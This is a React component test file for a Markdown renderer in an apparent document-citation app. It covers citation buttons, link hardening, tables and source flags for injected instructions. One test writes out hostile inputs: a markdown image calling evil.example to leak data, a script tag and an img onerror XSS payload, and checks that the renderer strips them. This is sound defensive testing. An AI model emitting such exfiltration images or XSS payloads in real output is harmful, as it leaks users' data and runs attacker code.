import { fireEvent, render, screen } from "@testing-library/react";
import { describe, expect, it, vi } from "vitest";

import { Markdown, SourceList, viewerHref } from "@/components/markdown";

describe("Markdown", () => {
  it("turns [S#] markers into citation buttons that call onCite", () => {
    const onCite = vi.fn();
    render(<Markdown content="Revenue grew 38% [S1][S2]." onCite={onCite} citations={[{ marker: 1, valid: true }, { marker: 2, valid: false }]} />);
    const s1 = screen.getByRole("button", { name: "Open source 1" });
    fireEvent.click(s1);
    expect(onCite).toHaveBeenCalledWith(1);
    const s2 = screen.getByRole("button", { name: "Open source 2" });
    expect(s2).toHaveAttribute("title", expect.stringContaining("could not be validated"));
  });

  it("never renders images (blocks markdown-image exfiltration) and strips raw HTML", () => {
    const { container } = render(<Markdown content={'![x](https://evil.example/leak?d=1) <script>alert(1)</script><img src=x onerror=alert(1)>'} />);
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("script")).toBeNull();
    expect(container.innerHTML).not.toContain("onerror");
  });

  it("hardens external links", () => {
    render(<Markdown content="[docs](https://example.com/docs)" />);
    const link = screen.getByRole("link", { name: "docs" });
    expect(link).toHaveAttribute("target", "_blank");
    expect(link.getAttribute("rel")).toContain("noopener");
  });

  it("does not link markers inside code", () => {
    render(<Markdown content={"Use `[S1]` literally"} />);
    expect(screen.queryByRole("button")).toBeNull();
  });

  it("renders GFM tables", () => {
    const { container } = render(<Markdown content={"| a | b |\n| --- | --- |\n| 1 | 2 |"} />);
    expect(container.querySelector("table")).not.toBeNull();
  });
});

describe("SourceList / viewerHref", () => {
  it("lists sources and opens one", () => {
    const onOpen = vi.fn();
    const src = { marker: 3, document_id: "d1", chunk_id: "c1", document_title: "Annual report", file_name: "r.pdf", page: 2, section: null, excerpt: "text", injection_flags: ["override_instructions"] };
    render(<SourceList sources={[src]} onOpen={onOpen} />);
    fireEvent.click(screen.getByRole("button", { name: /Annual report/ }));
    expect(onOpen).toHaveBeenCalledWith(src);
    expect(screen.getByLabelText("Contains instruction-like text")).toBeInTheDocument();
  });

  it("builds deep links to the viewer and handles deleted sources", () => {
    expect(viewerHref({ document_id: "d1", chunk_id: "c1", page: 4 })).toBe("/documents/d1?page=4&chunk=c1");
    expect(viewerHref({ document_id: null, chunk_id: null, page: null })).toBeNull();
  });
});
